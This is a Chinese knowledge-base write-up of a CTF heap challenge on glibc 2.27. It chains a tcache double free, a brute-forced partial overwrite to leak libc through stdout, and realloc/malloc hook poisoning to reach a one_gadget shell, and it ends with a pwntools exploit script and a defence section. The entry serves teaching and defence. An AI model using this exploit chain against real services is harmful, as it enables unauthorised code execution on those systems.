---
id: binary-pwn-heap-glibc227-tcache-dup-partial-overwrite-stdout-malloc-realloc-hook-onegadget
title: glibc 2.27 单指针限次 free 堆题：tcache double free + 3 字节部分覆写 fd 以 1/4096 爆破命中 stdout 指针槽泄 libc，再毒化 __malloc_hook/__realloc_hook 用 realloc 调栈打 one_gadget
type: scenario
domain: binary
path: binary/pwn/heap
technique: glibc227-tcache-dup-partial-overwrite-stdout-malloc-realloc-hook-onegadget
tags:
- pwn
- heap
- glibc-2.27
- tcache
- double-free
- partial-overwrite
- bruteforce
- stdout
- libc-leak
- malloc-hook
- realloc-hook
- one-gadget
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1307
  verified_at: '2026-12-15T19:47:40+08:00'
  notes: 已对照原文核对：delete 无索引直接 free(ptr) 不清空、free 配额 4 次、add 限制 size<=0x7f、libc-2.27、exp 的 0x3ed8b0/0x4f2c5 与 realloc+0xe 均与原文一致；爆破槽位细节为按 exp 推断（原文只写利用 code 段偏移 1/4096 爆破）。
url: /docs/binary/pwn/heap/binary-pwn-heap-glibc227-tcache-dup-partial-overwrite-stdout-malloc-realloc-hook-onegadget/
draft: false
kb_aliases:
- 单全局指针 free 无索引堆题
- tcache double free 部分覆写爆破
- 1/4096 爆破 stdout 指针槽
- tcache dup 泄 stdout
- __realloc_hook 调整栈帧打 one_gadget
- realloc+0xe 打 __malloc_hook
- 限次 free 配额 tcache dup
---

## 一句话结论

在 glibc 2.27、菜单只有 `add(size, buf)` / `delete()`（delete 无索引、直接 `free(ptr)` 且不清空）、free 次数被写死为 4 次的堆题里：连续两次 delete 即形成 tcache 自环（无 key 检查的 double free），对 tcache `fd` 的低 3 字节做部分覆写让 tcache 链跳到二进制映像内保存 stdout 指针的槽（依赖 PIE 映像与 brk 堆高位相同，12 位随机 → 约 1/4096 爆破），下一次 malloc 返回 `_IO_2_1_stdout_` 并写 `0xfbad1880` 伪 FILE 头部泄 libc；再把 0x60 tcache 毒化到 `__realloc_hook`，一次写入 `one_gadget` 与 `realloc+0xe`（分别覆盖 `__realloc_hook` 与 `__malloc_hook`），借 realloc 钩子调用多出的一层栈帧满足 one_gadget 栈约束后触发 malloc 拿 shell。

## 原理

- **单全局指针 + 无索引 free = 天然 double free**：`delete()` 里直接 `free(ptr)`（全局 ptr 不置空，也无"是否已释放"检查）且只有 `--dword_202014` 配额递减，连续两次 `delete()` 就把同一块 free 两次。glibc 2.27 的 tcache_entry 只有 `next` 无 key（key 检查是 2.29 才加入），第二次 free 后 `tcache->entries[tc_idx]` 仍指向 P 且 `P->next = P` 形成自环，之后可连续 malloc 同一块两次：第一次写的内容即成为下一次 tcache 头（任意地址分配原语）。配额 4 次恰好够两次 double free（一次泄 libc，一次打 hook）。
- **部分覆写 + 爆破**：fd 此时是堆地址 P。把 P 的低 3 字节覆写成固定值（exp 里 sendline 带 `\n`，写入 `"\x20\x60\n"` 即低 24 位 = `0x0a6020`）后，高 40 位仍是堆地址高位。PIE 可执行映像的 brk 堆紧跟映像 BSS 之后，堆指针与映像内数据地址共享高位，因此只改低 24 位就可能把 tcache 链引到二进制映像的数据段/代码段；低 12 位因页对齐固定、bit12–23 共 12 位随机 → 命中概率约 1/4096，靠远端反复重连爆破。
- **落到 stdout 指针槽再取 stdout**：按 exp 行为（`new(0x60,"\x60\x07")` 之后紧接 `new(0x60, 伪FILE)` 就拿到 stdout 泄漏），被爆破命中的 X 是一个"存放指向 stdout 的 libc 指针的槽"（如 GOT/数据槽）；tcache 把 X 弹出时把 `*(X)` 读成 next，于是 entries 变为 `_IO_2_1_stdout_`，下一次 malloc 直接返回 stdout 结构体地址。原文只写"利用堆和 code 段偏移爆破，几率 1/4096"，未展开该槽位细节，此处理解为按 exp 行为推断。
- **stdout 伪 FILE 泄 libc**：向 `_IO_2_1_stdout_` 写 `p64(0xfbad1880) + p64(0)*3 + "\x00"`：`_flags=0xfbad1880`（清 _IO_USER_BUF 等并置 write_base 相关位）、清零 read_ptr/read_end/read_base、只把 `_IO_write_base` 最低字节改小，使 `write_ptr - write_base` 成为一个跨越 libc 的读窗口；随后任一 stdout 输出/flush 即把这段 libc 数据打回来，收 6 字节 `0x7f` 结尾的泄漏减 `_IO_2_1_stdout_` 偏移（原文 0x3ed8b0）得 libc base。
- **realloc 调栈打 one_gadget**：0x60 tcache bin 再次 double free 后把 fd 写成 `__realloc_hook` 地址；glibc 2.27 中 `__realloc_hook` 紧挨 `__malloc_hook` 低 8 字节，连续写入 `p64(one_gadget) + p64(libc+realloc+0xe)` 即同时令 `__realloc_hook = one_gadget`、`__malloc_hook = realloc+0xe`。触发 malloc 时先跳 `__malloc_hook`（= realloc+0xe，realloc 内部路径），realloc 再经 `__realloc_hook` 调 one_gadget——比直接调多一层调用栈帧，`rsp` 对齐随之改变（原文 3 个 one_gadget 直接写 `__malloc_hook` 均不满足约束，用 realloc 调栈后成立），随后触发一次 malloc 即拿 shell。

## 触发条件

- glibc 2.27（tcache 无 key、`__malloc_hook`/`__realloc_hook` 仍有效），提供 libc 版本。
- 菜单只有 add/delete：delete 无索引直接 `free(全局 ptr)`、不置空、不检查是否已释放；free 次数限制较小（本题 4 次）但允许两次 double free。
- add 限大小（≤0x7f）并立即读入内容，可控制每次 tcache 分配写入的数据；无 edit/show。
- 允许部分覆写后的 1/4096 概率爆破（可反复连接）；PIE 映像与 brk 堆高位一致（PIE 可执行文件的 brk 紧随映像）。
- 已知目标 libc 的 `_IO_2_1_stdout_` 偏移与 `realloc` 符号、可用的 one_gadget。

## 利用步骤

1. `new(0x60,"aaa"); delete(); delete()`：0x60 请求对应 0x70 tcache bin 自环 `P->next=P`。
2. `new(0x60,"\x20\x60")`（sendline 带 `\n`，写 3 字节）：覆写 `P->next` 低 24 位为 `0x0a6020`；`new(0x60,"b")` 再次 pop P，tcache 头变为被覆写的目标 X。
3. `new(0x60,"\x60\x07")`：malloc 返回 X，同时 `entries = *(X)`（应等于 `_IO_2_1_stdout_`），并顺手写坏 X 处低 2 字节。
4. `new(0x60, p64(0xfbad1880)+p64(0)*3+"\x00")`：伪 FILE 写到 stdout；`recvuntil("\x7f")` 取 6 字节泄漏，`libc = leak - 0x3ed8b0`。
5. 第二次 double free（0x50 请求 → 0x60 bin）：`new(0x50,"a"); delete(); delete()`。
6. `new(0x50, p64(__realloc_hook)); new(0x50,"peanuts"); new(0x50, p64(one_gadget)+p64(libc+realloc+0xe))`：`__realloc_hook=one_gadget`、`__malloc_hook=realloc+0xe`。
7. `new(0x30,"b")` 触发 malloc → realloc 钩子路径 → one_gadget → shell。

## PoC

```python
from pwn import *
libc = ELF('./libc-2.27.so')
# 步骤1-2: tcache dup + 部分覆写爆破 (1/4096)
new(0x60, "aaa"); delete(); delete()
new(0x60, "\x20\x60")              # 写 P->next 低 3 字节(含 \n) = 0x0a6020
new(0x60, "b")
new(0x60, "\x60\x07")              # 落到 X, entries = *(X) = stdout
new(0x60, p64(0xfbad1880) + p64(0)*3 + "\x00")
libc_base = u64(recvuntil("\x7f")[8:8+6].ljust(8, "\x00")) - 0x3ed8b0
# 步骤5-7: 毒化 __realloc_hook/__malloc_hook
new(0x50, "a"); delete(); delete()
new(0x50, p64(libc.sym['__realloc_hook'] + libc_base))
new(0x50, "peanuts")
new(0x50, p64(libc_base + 0x4f2c5) + p64(libc_base + libc.sym['realloc'] + 0xe))
new(0x30, "b")                     # 触发 __malloc_hook -> realloc -> __realloc_hook -> one_gadget
```

（one_gadget 偏移 0x4f2c5 为原文 libc 版本所用值；爆破失败需重连。）

## 变体与关联

- 关联：[[binary-pwn-heap-glibc227-realloc-menu-tcache-fill-unsorted-stdout-partial-overwrite-freehook-onegadget]]（同为 glibc 2.27 stdout 低字节部分覆写泄 libc，但用填满 tcache 进 unsorted + 1/16 爆破，终点 free_hook）；
- 关联：[[ctf-pwn-glibc227-tcache-dup-stdout-leak-freehook-system]]（glibc 2.27 tcache dup + 0xfbad1880 stdout 泄 libc，但 bss 固定 stdout 地址，无需爆破，终点 free_hook=system）；
- 关联：[[binary-pwn-heap-calloc-tcache-overlap-realloc-hook-onegadget]]（`__realloc_hook=one_gadget` + `__malloc_hook=realloc+3` 的调栈手法，入口为 calloc 重叠泄 leak）；
- 关联：[[binary-pwn-heap-stdout-partial-overwrite-libc-leak]]（stdout 部分覆写泄 libc 的通用原理）；
- 关联：[[binary-pwn-heap-house-of-roman-fastbin-unsortedbin-malloc-hook-bruteforce]]（同为无 libc 泄露的 12 bit 爆破打 malloc_hook，但走 fastbin + unsorted bin attack，无 stdout 泄）。

## 检测与防御

- 审计信号：delete 直接 `free(全局指针)` 且不清零、无 in-use 判定；free 次数配额存在但 >2；libc 为 2.27 等无 tcache key 版本；程序提供给出的 libc 且允许反复连接（爆破容忍）。
- 防御：升级 glibc（2.29+ tcache key 防 double free，2.32+ safe-linking 防 fd 覆写，2.34+ 移除 hooks）；对 free 做指针置空与 double-free 检测；开启 PIE/ASLR 全套缓解；限制单连接重试或加验证码式的固定会话（对爆破类场景仅减弱）。
